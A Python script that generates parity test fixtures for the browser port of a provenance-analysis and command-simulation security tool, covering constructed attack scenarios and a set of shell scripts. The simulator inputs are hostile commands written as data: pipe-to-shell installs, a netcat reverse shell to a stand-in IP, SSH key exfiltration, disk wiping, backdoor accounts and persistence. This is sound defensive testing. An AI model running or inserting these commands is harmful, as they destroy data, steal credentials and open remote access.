"""Write web/tests/fixtures/causal-parity.json: inputs and the Python engine's answers, for the browser port's test.

The scenarios come from scripts/evaluate_causal_engine.py (constructed, seeded); they test that two implementations
agree, not how well either detects anything.
"""
from __future__ import annotations

import json
import random
import sys
from pathlib import Path

ROOT = Path(__file__).resolve().parents[1]
sys.path.insert(0, str(ROOT))
sys.path.insert(0, str(ROOT / "scripts"))

from evaluate_causal_engine import ATTACKS, BENIGN, Builder  # noqa: E402
from firstlight_prevention import plan, rule_proposals  # noqa: E402
from firstlight_provenance import analyse, build_graph, from_native_sensor, from_sysmon  # noqa: E402
from firstlight_simulator import simulate  # noqa: E402


def summary(events):
    graph = build_graph(events)
    result = analyse(graph)
    chains = []
    for chain in result["chains"]:
        prevention = plan(graph, chain)
        chains.append({
            "root": chain["root"], "confidence": chain["confidence"], "processes": chain["processes"],
            "findings": [{"code": f["code"], "strength": f["strength"], "evidence": f["evidence"], "nodes": f["nodes"], "title": f["title"]}
                         for f in chain["findings"]],
            "affected": chain["affected"], "timeline": [[row["time"], row["event_id"], row["what"]] for row in chain["timeline"]],
            "chosen": [[o["kind"], o["target"], o["covers"]] for o in prevention["chosen"]],
            "uncovered": prevention["uncovered"], "total_cost": prevention["total_cost"], "rules": rule_proposals(prevention),
        })
    return {"chains": chains, "notable": [n["path"] for n in result["unattributed_notable"]],
            "rejected": result["rejected_events"], "unattributed": result["unattributed_events"]}


def main() -> None:
    cases = []
    rng = random.Random(20261221)
    for family, make in list(ATTACKS.items()) + list(BENIGN.items()):
        for index in range(3):
            builder = Builder(random.Random(rng.random()))
            builder.noise(0, 600, builder.rng.randint(5, 30))
            make(builder)
            cases.append({"name": f"{family}-{index}", "format": "events", "input": builder.events})
    sysmon = [
        {"EventID": 1, "RecordID": 1, "UtcTime": "2026-12-21 10:00:00.000", "ProcessId": 100, "ParentProcessId": 4,
         "Image": "C:\\Program Files\\Microsoft Office\\WINWORD.EXE", "ParentImage": "C:\\Windows\\explorer.exe"},
        {"EventID": 1, "RecordID": 2, "UtcTime": "2026-12-21 10:00:05.000", "ProcessId": 200, "ParentProcessId": 100,
         "Image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "ParentImage": "C:\\Program Files\\Microsoft Office\\WINWORD.EXE"},
        {"EventID": 3, "RecordID": 3, "UtcTime": "2026-12-21 10:00:06.000", "ProcessId": 200,
         "Image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "DestinationIp": "45.33.32.156", "DestinationPort": 443},
        {"EventID": 11, "RecordID": 4, "UtcTime": "2026-12-21 10:00:07.000", "ProcessId": 200,
         "Image": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe", "TargetFilename": "C:\\Users\\a\\AppData\\Local\\Temp\\upd.exe"},
        {"EventID": 1, "RecordID": 5, "UtcTime": "2026-12-21 10:00:08.000", "ProcessId": 300, "ParentProcessId": 200,
         "Image": "C:\\Users\\a\\AppData\\Local\\Temp\\upd.exe", "ParentImage": "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe"},
    ]
    cases.append({"name": "sysmon-dropper", "format": "sysmon", "input": sysmon})
    native = [
        {"schema": "satark.native-event.v1", "event_id": "a" * 64, "observed_at_unix": 1_800_000_000, "event_type": "process_start", "severity": "low",
         "details": {"pid": 10, "ppid": 1, "executable": "/usr/bin/thunderbird", "cmdline": "thunderbird"}},
        {"schema": "satark.native-event.v1", "event_id": "b" * 64, "observed_at_unix": 1_800_000_005, "event_type": "process_start", "severity": "low",
         "details": {"pid": 20, "ppid": 10, "executable": "/usr/bin/bash", "cmdline": "bash -c x"}},
        {"schema": "satark.native-event.v1", "event_id": "c" * 64, "observed_at_unix": 1_800_000_006, "event_type": "network_connection", "severity": "info",
         "details": {"pid": 20, "executable": "/usr/bin/bash", "remote_ip": "45.33.32.156", "remote_port": 443}},
        {"schema": "satark.native-event.v1", "event_id": "d" * 64, "observed_at_unix": 1_800_000_008, "event_type": "file_modified", "severity": "high",
         "path": "/etc/cron.d/upd"},
    ]
    cases.append({"name": "native-sensor", "format": "native", "input": native})
    for case in cases:
        events = case["input"] if case["format"] == "events" else from_sysmon(case["input"]) if case["format"] == "sysmon" else from_native_sensor(case["input"])
        case["expected"] = summary(events)
    out = ROOT / "web" / "tests" / "fixtures" / "causal-parity.json"
    out.write_text(json.dumps({"note": "generated by scripts/generate_causal_parity_fixture.py; constructed scenarios",
                               "cases": cases}, separators=(",", ":")), encoding="utf-8")
    print(f"{len(cases)} cases -> {out} ({out.stat().st_size // 1024} KB)")
    home = "/home/user"
    listing = [f"{home}/docs/f{i}.docx" for i in range(30)] + [f"{home}/docs/sub/g{i}.txt" for i in range(5)] + \
        [f"{home}/.ssh/id_ed25519", "/etc/hosts", f"{home}/.bashrc", f"{home}/photos/a.jpg", f"{home}/photos/b.png"]
    scripts = {
        "ransom": "#!/bin/sh\ncurl -o /tmp/k https://example.invalid/k\nchmod +x /tmp/k\nrm -rf ~/docs/*\necho '@reboot /tmp/k' > /etc/cron.d/k\n"
                  "echo 'nohup /tmp/k &' >> ~/.bashrc\nhistory -c",
        "pipe_to_shell": "curl -fsSL https://example.invalid/install.sh | sudo bash\nwget -qO- x | sh",
        "decode_and_run": "echo aGk= | base64 -d | bash\neval \"$PAYLOAD\"",
        "harmless": "mkdir -p ~/build\ncd ~/build && make -j4\necho done\nls -la",
        "system": "systemctl enable evil.service\ndd if=/dev/zero of=/dev/sda bs=1M\nufw disable\niptables -F\niptables -A INPUT -j ACCEPT",
        "chmod_glob": "chmod 777 ~/docs/*\nchmod u+s /usr/bin/helper\nchown root:root ~/docs/f1.docx",
        "moves": "mv ~/docs ~/old_docs\ncp ~/photos/a.jpg ~/backup.jpg\nmkdir ~/archive\ncp ~/photos/b.png ~/archive\nmv ~/photos/* ~/archive",
        "find_delete": "find ~/docs -name '*.docx' -delete\nfind ~/photos -exec rm {} \\;",
        "accounts": "sudo useradd -m backdoor\necho 'backdoor:pw' | chpasswd\nsudo visudo",
        "schedulers": "crontab -l\ncrontab /tmp/jobs\nsudo crontab -r\nlaunchctl load ~/Library/LaunchAgents/x.plist\nschtasks /Create /SC ONLOGON /TN x\n"
                      "reg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v x\nsystemctl stop auditd\nsystemctl status nginx",
        "quoting": "rm -f \"/home/user/docs/f2.docx\" 'f3.docx' f4\\ x.docx\necho \"unclosed\ntouch a b c",
        "windows_paths": "rm -rf C:\\Users\\user\\docs\ncp C:/tmp/x.exe /etc/init.d/x",
        "tee_and_redirects": "echo key | tee -a ~/.ssh/authorized_keys\nprintf 'x' > /etc/ld.so.preload\ncat ~/.ssh/id_ed25519 > /tmp/stolen",
        "top_level": "rm -rf /\nsudo rm -rf ~\nrm -rf /etc\nrm -r ~/photos\nunset HISTFILE",
        "network_tools": "scp ~/.ssh/id_ed25519 user@host:/tmp\nnc -e /bin/sh 203.0.113.5 4444\nrsync -a ~/docs host:/b\nwget -O ~/tool https://x.invalid/t",
        "kill_and_misc": "sudo pkill -9 sshd\nkill 1234\nsleep 5\nexport X=1\ntrue && false || echo x; ls",
        "continuations": "rm -rf \\\n  ~/docs/sub\n# a comment\n   \ntouch ~/.config/autostart/x.desktop",
    }
    sims = []
    for name, script in scripts.items():
        for as_root in (False, True) if name in {"kill_and_misc", "schedulers"} else (False,):
            sims.append({"name": name + ("-root" if as_root else ""), "script": script, "listing": listing, "home": home,
                         "as_root": as_root, "expected": simulate(script, listing=listing, home=home, as_root=as_root)})
    out2 = ROOT / "web" / "tests" / "fixtures" / "simulator-parity.json"
    out2.write_text(json.dumps({"note": "generated by scripts/generate_causal_parity_fixture.py", "cases": sims}, separators=(",", ":")),
                    encoding="utf-8")
    print(f"{len(sims)} simulator cases -> {out2}")


if __name__ == "__main__":
    main()
